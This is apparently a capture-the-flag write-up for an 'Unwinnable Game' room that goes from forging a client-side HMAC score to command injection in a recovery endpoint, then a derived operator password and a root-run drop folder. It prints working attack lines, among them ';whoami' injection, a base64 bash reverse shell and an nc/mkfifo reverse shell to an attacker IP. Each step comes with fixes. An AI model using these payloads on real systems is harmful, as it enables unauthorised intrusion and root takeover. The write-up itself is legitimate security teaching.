---
difficulty: Easy
date: 2026-12-03
summary: Bypass an "unwinnable" client-side game, command-inject the prize vault's recovery relay, derive a deterministic operator password, then ride a root-watched drop folder to root.
tags: [web, command-injection, weak-crypto, privesc]
---

# SQ1: The Unwinnable Game

The first room of the **2026 Advent of Cyber Sidequests**. Cypher Creek's files were locked up five years ago, and a ransom portal in the town square promises them back if you *beat the Yeti's game*. Nobody ever has — by design. The whole point, as the brief says, is to get onto the machine behind the portal **by refusing to play it fair**. Five flags, recon to root.

## Recon

```
nmap -p- --min-rate 2000 -T4 10.114.186.37
nmap -sCV -p22,31337 10.114.186.37
```

| Port | Service | Notes |
|------|---------|-------|
| 22/tcp | OpenSSH 9.6p1 (Ubuntu) | No creds yet — park it. |
| 31337/tcp | HTTP — Flask via Werkzeug/3.1.9, Python/3.12.3 | "Cypher Creek Ransom Portal". The game. **This is the whole box.** |

The leetspeak port is a wink; everything lives on the Flask app. A whack-a-mole game greets you: *"Click the Yeti before he vanishes."*

## Foothold, part 1 — the unwinnable game is a client-side lie

The portal pulls in two scripts: `/static/sha256.js` (a pure-JS SHA-256 + HMAC-SHA256 implementation) and `/static/game.js`. Reading `game.js` tells you why nobody wins — the reaction window shrinks exponentially every round:

```js
Math.max(1000 * Math.pow(0.75, round - 1), 10)   // round 10 ≈ 75ms, floor 10ms
```

By round ten you're below human reaction time. It's *meant* to be unwinnable. But look at how a win is reported. When the game ends, `submitScore()` signs your score with HMAC-SHA256 and POSTs `{score, sig}` to `/api/score`; if the server replies `won: true`, the browser redirects to `/vault`.

The fatal flaw: **the signing happens in the browser.** The HMAC key `SCORE_SECRET` is hardcoded in `game.js`, and `submitScore()` / `hmacSha256Hex()` sit in global scope. The client holds both the key and the algorithm, so the server has no way to tell a legitimately-earned score from a forged one.

So we forge one. Open DevTools and call the game's own function with a winning score:

```js
submitScore(9999)
```

The server accepts the signature (it was made with its own secret), returns `won: true`, and drops us at `/vault`.

> **Flag 1** — on `/vault`: `THM{redacted}`

**Fix:** never trust a client-side scoreboard. Compute and verify the score/signature server-side, and never ship the secret to the browser.

## Foothold, part 2 — command injection in the recovery relay

`/vault` is a "File recovery" form: *"Name a household and the relay will pull their files back out of the stream and restore them."* It POSTs `household=<value>` to `POST /api/recover`, and the JSON response echoes the relay's output.

Probing it in Repeater is instructive. A valid name (`creekside_inn`) restores cleanly; a partial name reports "no bundle". But feeding it a stray quote triggers a Python error that leaks the whole command:

```
Command '/opt/cypher-stream/recover.sh 'creekside_inn'' returned non-zero exit status 2.
```

The backend shells out to `/opt/cypher-stream/recover.sh '<household>'` and reports a `CalledProcessError` on failure. The household name is passed straight through to a shell. A bare `;` is all it takes:

```
household=;whoami      →      relay
```

(URL-encode the body — `;` is `%3B`.) No quote-breakout needed; the injected command just runs. That's RCE as the web user **`relay`**. The user flag reads straight out:

```
household=;cat ../user.txt      # relative to /home/relay/relay-app
```

> **Flag 2** — `/home/relay/user.txt`: `THM{redacted}`

For comfort, upgrade to a real shell. One gotcha worth noting: when you base64 a reverse-shell payload into a urlencoded body, the `+` and `=` characters in the base64 **must** be encoded too (`%2B`, `%3D`, `|` → `%7C`) — a raw `+` decodes to a space and corrupts the blob (`base64: invalid input`). The working payload:

```
household=%3Becho%20<base64>%7Cbase64%20-d%7Cbash
```

with `rlwrap nc -lvnp 4444` listening on `10.114.86.163`, then the usual `python3 -c 'import pty;pty.spawn("/bin/bash")'`.

**Fix:** never build a shell string from user input. Use `subprocess.run([...], shell=False)` with an argument list, and allowlist valid household names.

## Looking around as `relay`

`/opt/cypher-stream/` is where the relay lives (the directory is owned by `relay`; its parent `/opt` is root's):

```
-rwxr-x--- relay relay   40  flag_enum.txt
-rwxr-x--- relay relay  730  keygen.py
drwxr-x--- relay relay 4096  queue/            (household .enc bundles)
-rwxr-x--- relay relay  876  recover.sh         (the script /api/recover runs)
-rw-r--r-- root  root  1087  relay-maintenance-runner.py   (root-owned)
```

The relay left a note to itself:

```
cat /opt/cypher-stream/flag_enum.txt
```

> **Flag 3** — `/opt/cypher-stream/flag_enum.txt`: `THM{redacted}`

## Privilege escalation, part 1 — the same recipe, every time

`keygen.py` is the "operator key rotation utility." Its comment proudly explains that it regenerates the operator maintenance account's password on every re-image so they "never ship the same password twice" — derived from the box's own hostname plus a fixed salt. *Deterministic, no state to lose.* That determinism is exactly the problem:

```python
ROTATION_SALT = "ransommit-cypher-2026"
operator_password = sha256(hostname + ROTATION_SALT).hexdigest()[:16]
```

Everything that goes into it is knowable from our shell — `hostname` is `tryhackme-2404`, and the salt is right there in the file. Reproduce the "recipe" (or just run `python3 keygen.py`, which prints it) to recover the operator's password, then switch user:

```bash
su operator        # password: <redacted — derived from keygen.py>
cd ~ && cat operator.txt
```

> **Flag 4** — `/home/operator/operator.txt`: `THM{redacted}`

**Fix:** generate per-deployment secrets from a CSPRNG, not `sha256(hostname + hardcoded_salt)`. A password anyone can recompute from public facts isn't a secret.

## Privilege escalation, part 2 — who really runs the relay

Operator's home has a `README` from the Yeti:

> *"You don't get sudo. You know why. Whatever needs doing that requires root — a restart, a cleanup, a config reload — drop it in `maintenance/` and it gets picked up and actioned within a few seconds."*

So a **root** process (`relay-maintenance-runner.py`) watches `~/maintenance/` and executes whatever `operator` drops there. An unprivileged-user-writable folder, run as root, on a few-second loop — that's the privesc handed to us in plain English.

Verify it first with a harmless canary — drop a file that curls back to a listener:

```bash
echo "curl 10.114.86.163" > canary
mv canary maintenance/     # instant hit on `python3 -m http.server`
```

It fires within seconds, as root. Now swap the canary for a reverse shell:

```bash
# AttackBox: nc -lvnp 4444
echo 'rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc 10.114.86.163 4444 > /tmp/f' > payload
mv payload maintenance/
```

A root shell lands on the listener. `whoami` → `root`.

```bash
cat /root/root.txt
```

> **Flag 5** — `/root/root.txt`: `THM{redacted}`

And the answer to the room's real question — *who's running this?* — is in `/root/callback.conf`: the relay uplinks to `relay.mt-ransommit.summit`, operator `the_bandit_yeti`, with a note reading *"the town pays the toll or the town stays dark."* It was never a Yeti. (And that uplink host looks like the thread into the next Sidequest.)

**Fix:** never auto-execute user-writable content as root. If a privileged helper must action requests from a lower-privilege user, it should accept a constrained, validated job spec (an allowlist of named actions) — not run arbitrary files dropped into a writable directory.

## The full path

Client-side HMAC scoreboard bypass (`submitScore(9999)`) → `/vault` → command injection in `/api/recover` (`household=;cmd`) as `relay` → user flag → deterministic operator password from `keygen.py` → `su operator` → root-watched `~/maintenance/` drop folder executes a dropped reverse shell → **root**.

## Remediation summary

- **Scoreboard:** sign and validate scores server-side; keep the HMAC secret off the client.
- **Recovery relay:** parameterise the subprocess call (`shell=False`, arg list) and allowlist household names — never interpolate user input into a shell string.
- **Operator credentials:** random per-deploy secrets, not a hostname-plus-salt derivation anyone can reproduce.
- **Maintenance runner:** don't execute files from a user-writable folder as root; use a validated, allowlisted job interface.
